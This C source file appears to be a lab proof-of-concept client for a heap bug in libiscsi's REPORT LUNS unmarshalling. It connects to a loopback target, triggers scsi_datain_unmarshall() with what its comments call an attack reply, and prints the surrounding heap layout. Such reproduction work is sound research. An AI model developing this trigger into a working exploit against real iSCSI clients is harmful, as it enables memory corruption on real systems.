/*
 * Loopback-only iSCSI client for the REPORT LUNS data-in WRITE-4.
 *
 * Connects to a target this lab started on 127.0.0.1, issues REPORT LUNS
 * through iscsi_reportluns_sync()/iscsi_scsi_command_sync(), then calls
 * scsi_datain_unmarshall() on the task returned from the wire.  The plain
 * build prints heap layout around the wrapped scsi_malloc() allocation.
 */
#include <malloc.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "iscsi.h"
#include "scsi-lowlevel.h"

/* Mirrors the private struct in lib/scsi-lowlevel.c. */
struct lab_alloc_memory {
	struct lab_alloc_memory *next;
	char buf[0];
};

int main(int argc, char **argv)
{
	const char *portal = "127.0.0.1:3260";
	const char *target = "iqn.2026-11.lab.example:libiscsiluns";
	struct iscsi_context *iscsi;
	struct scsi_task *task;
	struct scsi_reportluns_list *list;
	struct lab_alloc_memory *mem;
	int rc = 2;

	if (argc > 1)
		portal = argv[1];
	if (argc > 2)
		target = argv[2];

	iscsi = iscsi_create_context("iqn.2026-11.lab.example:initiator");
	if (iscsi == NULL)
		return 2;
	iscsi_set_log_level(iscsi, 6);
	if (iscsi_set_session_type(iscsi, ISCSI_SESSION_NORMAL) != 0)
		goto out;
	if (iscsi_set_targetname(iscsi, target) != 0)
		goto out;
	if (iscsi_connect_sync(iscsi, portal) != 0) {
		fprintf(stderr, "connect failed: %s\n", iscsi_get_error(iscsi));
		goto out;
	}
	if (iscsi_login_sync(iscsi) != 0) {
		fprintf(stderr, "login failed: %s\n", iscsi_get_error(iscsi));
		goto out;
	}
	printf("login=ok portal=%s target=%s\n", portal, target);

	task = iscsi_reportluns_sync(iscsi, SCSI_REPORTLUNS_REPORT_ALL_LUNS, 16);
	if (task == NULL) {
		fprintf(stderr, "reportluns failed: %s\n", iscsi_get_error(iscsi));
		rc = 3;
		goto out;
	}
	printf("wire_task=datain_size=%d status=%d\n",
	       task->datain.size, task->status);
	if (task->datain.size >= 4)
		printf("wire_first_word=%02x%02x%02x%02x\n",
		       task->datain.data[0], task->datain.data[1],
		       task->datain.data[2], task->datain.data[3]);

	list = scsi_datain_unmarshall(task);
	printf("unmarshall=%p", (void *)list);
	if (list != NULL)
		printf(" num=%u (%d)", list->num, (int)list->num);
	printf("\n");

	if (list != NULL) {
		mem = (struct lab_alloc_memory *)((char *)list -
			sizeof(struct lab_alloc_memory));
		printf("heap list=%p mem=%p usable=%zu header_next=%p task_mem=%p\n",
		       (void *)list, (void *)mem, malloc_usable_size(mem),
		       (void *)mem->next, (void *)task->mem);
		/* Only the attack reply has slack after list->num. */
		if (task->datain.size == 4)
			printf("heap bytes after list num: %02x %02x\n",
			       ((unsigned char *)list)[4],
			       ((unsigned char *)list)[5]);
	}
	fflush(stdout);
	rc = 0;
	scsi_free_scsi_task(task);
out:
	iscsi_disconnect(iscsi);
	iscsi_destroy_context(iscsi);
	return rc;
}
